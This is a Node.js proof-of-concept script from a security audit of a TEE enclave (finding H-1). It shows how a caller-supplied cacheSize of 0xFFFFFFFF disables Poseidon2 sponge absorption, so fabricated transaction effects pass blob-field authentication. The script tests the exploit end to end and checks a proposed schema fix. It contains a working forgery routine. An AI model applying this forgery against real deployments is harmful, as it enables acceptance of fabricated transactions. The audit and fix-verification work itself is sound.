#!/usr/bin/env node
/**
 * PoC for audit finding H-1 — blob-field authentication bypass in the oxide TEE enclave.
 *
 * Claim under test
 * ----------------
 * `verifyAndDecodeBlockBlobFields` (yarn-project/tee-enclave/src/verify_and_decode_tx_effects.ts) exists to prove
 * that a caller-supplied `blockBlobFields` stream is the one a block actually committed to. It does that by
 * replaying the checkpoint's Poseidon2 sponge across two checks:
 *
 *   check A  (verifyPreviousBlockEndSponge)     squeeze(clone(S))            == previousBlockHeader.spongeBlobHash
 *   check B  (verifyAndDecodeBlockBlobFields)   squeeze(absorb(clone(S), F)) == txBlockHeader.spongeBlobHash
 *
 * `S` is `hints.previousBlockEndSpongeBlob`, rebuilt from raw caller input by `spongeBlobSchema`
 * (yarn-project/oxide-lib/src/types.ts:144-161). That schema types `cacheSize` as `schemas.Integer`, which is
 * `z.coerce.number().int()` — no minimum, no maximum. The sponge only works for `cacheSize` in [0, 3].
 *
 * At `cacheSize = 0xFFFFFFFF`, `Poseidon2Sponge.absorb` writes each field to `cache[4294967295]`. That index is one
 * past the largest valid JavaScript array index, so it becomes a string property: `cache.length` stays 3, the
 * `cacheSize == cache.length` test never fires again, the sponge never duplexes, and every absorbed field is
 * discarded. Check B then computes exactly what check A computed, for any F.
 *
 * Run
 * ---
 *   cd yarn-project && yarn workspace @oxide/oxide-lib run build && yarn workspace @oxide/tee-enclave run build
 *   node security-audit/repro/h1_sponge_bypass.mjs
 *
 * Exit code 0 = the bypass reproduced (vulnerability present). Exit code 1 = it did not (fix has landed).
 */

const WS = new URL('../../yarn-project/', import.meta.url);
const M = p => import(new URL(p, WS).href);

const { SpongeBlob, Poseidon2Sponge } = await M('node_modules/@aztec/blob-lib/dest/index.js');
const { encodeBlockBlobData, makeBlockEndBlobData } = await M('node_modules/@aztec/blob-lib/dest/encoding/index.js');
const { Fr } = await M('node_modules/@aztec/foundation/dest/curves/bn254/index.js');
const { poseidon2HashWithSeparator } = await M('node_modules/@aztec/foundation/dest/crypto/poseidon/index.js');
const { MembershipWitness } = await M('node_modules/@aztec/foundation/dest/trees/index.js');
const { jsonStringify } = await M('node_modules/@aztec/foundation/dest/json-rpc/index.js');
const { ARCHIVE_HEIGHT, DomainSeparator } = await M('node_modules/@aztec/constants/dest/constants.js');
const { makeBlockHeader } = await M('node_modules/@aztec/stdlib/dest/tests/factories.js');
const { BlockHeader, TxEffect } = await M('node_modules/@aztec/stdlib/dest/tx/index.js');
const { verifyAndDecodeBlockBlobFields, verifyAndDecodeArchivedTxEffects } =
  await M('tee-enclave/dest/verify_and_decode_tx_effects.js');
const { publicInput } = await M('oxide-lib/dest/constrained.js');
const { TxEffectsHintsSchema } = await M('oxide-lib/dest/types.js');

/** The one value of cacheSize that survives clone() and neutralises absorb(). */
const POISON_CACHE_SIZE = 0xffffffff;

const results = [];
const check = (name, pass, detail = '') => {
  results.push({ name, pass });
  console.log(`   ${pass ? 'PASS' : 'FAIL'}  ${name}${detail ? `  — ${detail}` : ''}`);
};
const h = f => f.toString().slice(0, 18) + '…';

// ---------------------------------------------------------------------------
// helpers
// ---------------------------------------------------------------------------

const merkle = (l, r) => poseidon2HashWithSeparator([l, r], DomainSeparator.MERKLE_HASH);

/** Sparse archive tree over {leafIndex: leaf}; returns the root and a sibling path per index. */
async function buildArchive(leaves) {
  const zeros = [Fr.ZERO];
  for (let i = 0; i < ARCHIVE_HEIGHT; i++) zeros.push(await merkle(zeros[i], zeros[i]));
  let level = new Map(Object.entries(leaves).map(([k, v]) => [BigInt(k), v]));
  const paths = new Map([...level.keys()].map(k => [k, []]));
  for (let d = 0; d < ARCHIVE_HEIGHT; d++) {
    for (const [k, path] of paths) path.push(level.get((k >> BigInt(d)) ^ 1n) ?? zeros[d]);
    const next = new Map();
    for (const [idx, val] of level) {
      const parent = idx >> 1n;
      if (next.has(parent)) continue;
      const sib = level.get(idx ^ 1n) ?? zeros[d];
      next.set(parent, (idx & 1n) === 0n ? await merkle(val, sib) : await merkle(sib, val));
    }
    level = next;
  }
  return { root: level.get(0n), paths };
}

function makeHeader({ blockNumber, slotNumber, spongeBlobHash }) {
  const base = makeBlockHeader(1234, { blockNumber, slotNumber });
  return BlockHeader.from({
    lastArchive: base.lastArchive,
    state: base.state,
    spongeBlobHash,
    globalVariables: base.globalVariables,
    totalFees: base.totalFees,
    totalManaUsed: base.totalManaUsed,
  });
}

/** A block blob stream carrying exactly the tx effects the caller names. */
function blockStreamOf(txEffects, { isFirstBlock = false, seed = 5 } = {}) {
  return encodeBlockBlobData({
    txs: txEffects.map(e => e.toTxBlobData()),
    ...makeBlockEndBlobData({ seed, blockEndMarker: { numTxs: txEffects.length }, isFirstBlock }),
  });
}

function txEffect({ fee, noteHashes = [], nullifiers = [], l2ToL1Msgs = [] }) {
  const base = TxEffect.empty();
  return TxEffect.from({
    revertCode: base.revertCode,
    txHash: base.txHash,
    transactionFee: new Fr(fee),
    noteHashes,
    nullifiers,
    l2ToL1Msgs,
    publicDataWrites: [],
    privateLogs: [],
    publicLogs: [],
    contractClassLogs: [],
  });
}

/**
 * THE FORGERY. Universal: works from any genuine end-of-block sponge, with no cryptographic work.
 *
 * `performDuplex` folds `cache[i]` into `state[i]` only for `i < cacheSize`, and it caps that loop at
 * `cache.length` (3). So raising cacheSize from its genuine value c to 0xFFFFFFFF makes the duplex additionally
 * fold cache[c..2] — stale slots the honest sponge ignores. Zeroing those slots makes the forged sponge squeeze
 * to bit-identical output while neutralising absorb entirely.
 *
 * The attacker needs no secret: blob data is DA, so the genuine sponge state is public and replayable.
 */
function forgeSponge(genuine) {
  const g = genuine.clone();
  const cache = [0, 1, 2].map(i => (i < g.sponge.cacheSize ? g.sponge.cache[i] : Fr.ZERO));
  return new SpongeBlob(new Poseidon2Sponge(cache, [...g.sponge.state], POISON_CACHE_SIZE, false), 0);
}

// ---------------------------------------------------------------------------
// An honest 4-block checkpoint, replayed exactly as the enclave would replay it.
// ---------------------------------------------------------------------------

const HONEST_TX = txEffect({ fee: 1n, noteHashes: [new Fr(0x1111n)], nullifiers: [new Fr(0x2222n)] });
const chain = [];
{
  const running = SpongeBlob.init();
  for (let i = 0; i < 4; i++) {
    const numTxs = 1 + (i % 2);
    const fields = blockStreamOf(Array.from({ length: numTxs }, () => HONEST_TX), { isFirstBlock: i === 0, seed: 11 + i });
    const stateBefore = running.clone();
    await running.absorb(fields);
    chain.push({ i, numTxs, fields, stateBefore, hashAfter: await running.clone().squeeze() });
  }
}

// The attacker's payload: a transaction that never happened.
const FABRICATED = txEffect({
  fee: 0xdeadbeefn,
  noteHashes: [new Fr(0xf00d1n), new Fr(0xf00d2n)],
  nullifiers: [new Fr(0xbad1n)],
  l2ToL1Msgs: [new Fr(0xbad2n)],
});
const FABRICATED_FIELDS = blockStreamOf([FABRICATED], { seed: 77 });

console.log('\n================ H-1 PoC: blob-field authentication bypass ================');
console.log(`enclave code: yarn-project/tee-enclave/dest/verify_and_decode_tx_effects.js`);
console.log(`sponge:       @aztec/blob-lib SpongeBlob / Poseidon2Sponge (real, not a model)`);
console.log(`ARCHIVE_HEIGHT=${ARCHIVE_HEIGHT}  SpongeBlob.MAX_FIELDS=${SpongeBlob.MAX_FIELDS}`);

// ---------------------------------------------------------------------------
console.log('\n§0  The poisoned value is reachable over the wire');
// ---------------------------------------------------------------------------
{
  const target = chain[1];
  const hints = {
    txBlockHeader: makeHeader({ blockNumber: 101, slotNumber: 42, spongeBlobHash: target.hashAfter }),
    previousBlockEndSpongeBlob: target.stateBefore,
    previousBlockHeader: makeHeader({ blockNumber: 100, slotNumber: 42, spongeBlobHash: chain[0].hashAfter }),
    previousBlockArchiveMembershipWitness: new MembershipWitness(
      ARCHIVE_HEIGHT, 100n, Array.from({ length: ARCHIVE_HEIGHT }, () => Fr.ZERO)),
    blockBlobFields: target.fields,
    txIndexInBlock: 0,
  };
  // Exactly what the enclave does: JSON off the socket -> parseParams -> method schema.
  const wire = JSON.parse(jsonStringify(hints));
  check('honest hints survive the real TxEffectsHintsSchema', !!(await TxEffectsHintsSchema.parseAsync(wire)));
  console.log(`         wire form of the sponge: {cache:[3], state:[4], cacheSize:${wire.previousBlockEndSpongeBlob.sponge.cacheSize}, squeezeMode:${wire.previousBlockEndSpongeBlob.sponge.squeezeMode}}`);

  wire.previousBlockEndSpongeBlob.sponge.cacheSize = POISON_CACHE_SIZE;
  const parsed = await TxEffectsHintsSchema.parseAsync(wire).catch(e => e);
  check('schema ACCEPTS cacheSize = 0xFFFFFFFF (4294967295)',
    !(parsed instanceof Error) && parsed.previousBlockEndSpongeBlob.sponge.cacheSize === POISON_CACHE_SIZE,
    parsed instanceof Error ? parsed.message.slice(0, 60) : 'value survives into the SpongeBlob instance');
}

// ---------------------------------------------------------------------------
console.log('\n§1  Baseline: the authentication check works, and rejects a fabricated stream');
// ---------------------------------------------------------------------------
{
  const t = chain[1];
  const honest = await verifyAndDecodeBlockBlobFields(
    publicInput(t.stateBefore, 'poc'), t.fields, false, publicInput(t.hashAfter, 'poc'));
  check('honest sponge + honest fields  -> accepted', honest.txs.length === t.numTxs,
    `decoded ${honest.txs.length} txs`);

  let rejected = false;
  try {
    await verifyAndDecodeBlockBlobFields(
      publicInput(t.stateBefore, 'poc'), FABRICATED_FIELDS, false, publicInput(t.hashAfter, 'poc'));
  } catch (e) { rejected = /Sponge blob hash mismatch/.test(e.message); }
  check('honest sponge + FABRICATED fields -> rejected', rejected, 'Sponge blob hash mismatch');
}

// ---------------------------------------------------------------------------
console.log('\n§2  The bypass: one integer defeats the check, at every block boundary');
// ---------------------------------------------------------------------------
{
  let allPassA = true;
  console.log('         boundary | genuine cacheSize | forged sponge squeezes to H_prev');
  for (let i = 1; i < chain.length; i++) {
    const genuine = chain[i].stateBefore;
    const hPrev = chain[i - 1].hashAfter;
    const ok = (await forgeSponge(genuine).clone().squeeze()).equals(hPrev);
    allPassA &&= ok;
    console.log(`            ${i}     |         ${genuine.sponge.cacheSize}         |               ${ok}`);
  }
  check('forged sponge satisfies check A at every boundary', allPassA);

  const t = chain[1];
  const forged = forgeSponge(t.stateBefore);
  const hPrev = chain[0].hashAfter;
  let acceptedAll = true;
  for (const [label, fields] of [
    ['the attacker\'s fabricated tx', FABRICATED_FIELDS],
    ['an unrelated 3-tx stream', blockStreamOf([FABRICATED, HONEST_TX, FABRICATED], { seed: 91 })],
    ['a 40-tx stream', blockStreamOf(Array.from({ length: 40 }, () => FABRICATED), { seed: 92 })],
  ]) {
    try {
      const d = await verifyAndDecodeBlockBlobFields(publicInput(forged, 'poc'), fields, false, publicInput(hPrev, 'poc'));
      console.log(`         accepted: ${label.padEnd(30)} (${String(fields.length).padStart(4)} fields -> ${d.txs.length} txs)`);
    } catch (e) { acceptedAll = false; console.log(`         REJECTED: ${label} — ${e.message.slice(0, 50)}`); }
  }
  check('check B accepts arbitrary blob streams under the forged sponge', acceptedAll);
}

// ---------------------------------------------------------------------------
console.log('\n§3  End to end through the real entry point, against a real archive tree');
// ---------------------------------------------------------------------------
async function endToEnd({ hPrev, hTx, fields, sponge }) {
  const prevHdr = makeHeader({ blockNumber: 100, slotNumber: 42, spongeBlobHash: hPrev });
  const txHdr = makeHeader({ blockNumber: 101, slotNumber: 42, spongeBlobHash: hTx });
  const { root, paths } = await buildArchive({ 100: await prevHdr.hash(), 101: await txHdr.hash() });
  const mw = i => new MembershipWitness(ARCHIVE_HEIGHT, BigInt(i), paths.get(BigInt(i)));
  const hints = {
    archiveMembershipWitness: mw(101),
    txEffectsHints: {
      txBlockHeader: txHdr,
      previousBlockEndSpongeBlob: sponge,
      previousBlockHeader: prevHdr,
      previousBlockArchiveMembershipWitness: mw(100),
      blockBlobFields: fields,
      txIndexInBlock: 0,
    },
  };
  try {
    const { txEffect: te } = await verifyAndDecodeArchivedTxEffects(hints, publicInput(root, 'archive root verified on L1'));
    return { ok: true, te };
  } catch (e) { return { ok: false, err: e.message }; }
}
{
  const t = chain[1];
  const hPrev = chain[0].hashAfter;

  const r1 = await endToEnd({ hPrev, hTx: t.hashAfter, fields: t.fields, sponge: t.stateBefore });
  check('honest sponge + honest fields -> accepted', r1.ok, r1.ok ? `fee=${r1.te.transactionFee.toBigInt()}` : r1.err.slice(0, 50));

  const r2 = await endToEnd({ hPrev, hTx: t.hashAfter, fields: FABRICATED_FIELDS, sponge: t.stateBefore });
  check('honest sponge + fabricated fields -> rejected', !r2.ok, r2.ok ? 'ACCEPTED' : r2.err.slice(0, 45));

  // Realistic: two genuine consecutive blocks, so H_prev != H_tx.
  const r3 = await endToEnd({ hPrev, hTx: t.hashAfter, fields: FABRICATED_FIELDS, sponge: forgeSponge(t.stateBefore) });
  check('forged sponge, H_prev != H_tx -> still rejected', !r3.ok, r3.ok ? 'ACCEPTED' : r3.err.slice(0, 45));

  // The precondition met: the enclave hands back a transaction that never existed.
  const r4 = await endToEnd({ hPrev, hTx: hPrev, fields: FABRICATED_FIELDS, sponge: forgeSponge(t.stateBefore) });
  check('forged sponge, H_prev == H_tx -> FABRICATED TX ACCEPTED', r4.ok,
    r4.ok ? `fee=0x${r4.te.transactionFee.toBigInt().toString(16)} noteHashes=[${r4.te.noteHashes.map(f => '0x' + f.toBigInt().toString(16)).join(',')}] nullifiers=[${r4.te.nullifiers.map(f => '0x' + f.toBigInt().toString(16)).join(',')}]` : r4.err.slice(0, 60));
  if (r4.ok) {
    const asExpected = r4.te.transactionFee.toBigInt() === 0xdeadbeefn && r4.te.noteHashes.length === 2;
    check('  …and it is byte-for-byte the attacker\'s chosen TxEffect', asExpected);
  }
}

// ---------------------------------------------------------------------------
console.log('\n§4  What actually blocks the end-to-end attack today');
// ---------------------------------------------------------------------------
{
  // Both checks compute the same value under the forgery, so the attack needs two archive-authenticated
  // consecutive same-slot blocks with an identical spongeBlobHash. That means block n+1 absorbed nothing.
  const blockEndOnly = blockStreamOf([], { seed: 3 });
  check('an empty block still contributes block-end fields', blockEndOnly.length > 0,
    `${blockEndOnly.length} fields (NUM_BLOCK_END_BLOB_FIELDS), so the running sponge always advances`);

  let everEqual = false;
  for (let i = 1; i < chain.length; i++) everEqual ||= chain[i].hashAfter.equals(chain[i - 1].hashAfter);
  check('no two consecutive honest blocks share a spongeBlobHash', !everEqual);

  // The other branch of verifyPreviousBlockEndSponge pins the sponge byte-for-byte, so it is not reachable.
  const forgedInit = forgeSponge(SpongeBlob.init());
  check('first-block-in-checkpoint branch is immune (exact-bytes compare)',
    !forgedInit.toBuffer().equals(SpongeBlob.init().toBuffer()));
}

// ---------------------------------------------------------------------------
console.log('\n§5  0xFFFFFFFF is the only usable value');
// ---------------------------------------------------------------------------
{
  const t = chain[1];
  const probe = async cs => {
    const s = new SpongeBlob(new Poseidon2Sponge([...t.stateBefore.sponge.cache], [...t.stateBefore.sponge.state], cs, false), 0);
    try {
      const a = (await s.clone().squeeze()).toString();
      const c = s.clone();
      await c.absorb(FABRICATED_FIELDS);
      return { a, b: (await c.squeeze()).toString() };
    } catch (e) { return { err: e.message.split('\n')[0].slice(0, 44) }; }
  };
  let onlyPoison = true;
  for (const cs of [0, 1, 2, 3, 4, 5, 100, 65535, 2 ** 31, 2 ** 32 - 2, POISON_CACHE_SIZE]) {
    const r = await probe(cs);
    const neutralised = !r.err && r.a === r.b;
    if (neutralised && cs !== POISON_CACHE_SIZE) onlyPoison = false;
    console.log(`         cacheSize=${String(cs).padStart(10)}  ${r.err ? `throws: ${r.err}` : neutralised ? 'ABSORB NEUTRALISED' : 'absorb works normally'}`);
  }
  check('only 0xFFFFFFFF neutralises absorb', onlyPoison,
    'below it the array grows into a hole and throws; above it clone() rejects the UInt32BE');
}

// ---------------------------------------------------------------------------
console.log('\n§6  The proposed fix blocks it at the schema');
// ---------------------------------------------------------------------------
{
  const { z } = await M('node_modules/zod/index.js');
  const { schemas } = await M('node_modules/@aztec/foundation/dest/schemas/index.js');
  // Exactly the refinement proposed in the report for oxide-lib/src/types.ts.
  const fixedCacheSize = schemas.Integer.refine(
    n => Number.isInteger(n) && n >= 0 && n <= 3, 'sponge.cacheSize must be in [0, 3]');
  const fixedSqueezeMode = z.literal(false);

  const bad = await fixedCacheSize.safeParseAsync(POISON_CACHE_SIZE);
  check('fixed schema rejects cacheSize = 0xFFFFFFFF', !bad.success);
  const good = await Promise.all([0, 1, 2, 3].map(n => fixedCacheSize.safeParseAsync(n)));
  check('fixed schema still accepts every legal cacheSize', good.every(r => r.success));
  check('fixed schema rejects squeezeMode = true', !(await fixedSqueezeMode.safeParseAsync(true)).success);
}

// ---------------------------------------------------------------------------
const failed = results.filter(r => !r.pass);
console.log('\n================================ verdict ================================');
if (failed.length === 0) {
  console.log('H-1 REPRODUCED. Every assertion held against the real enclave build.');
  console.log('The enclave accepts an attacker-chosen blob stream as authenticated whenever');
  console.log('previousBlockHeader.spongeBlobHash == txBlockHeader.spongeBlobHash. That equality');
  console.log('does not occur between honest consecutive blocks, which is the only thing');
  console.log('standing between this defect and forged tx effects on a pinned archive root.');
  process.exit(0);
}
console.log(`NOT reproduced — ${failed.length} assertion(s) failed:`);
for (const f of failed) console.log(`  - ${f.name}`);
console.log('If the schema now rejects cacheSize = 0xFFFFFFFF, the fix has landed.');
process.exit(1);
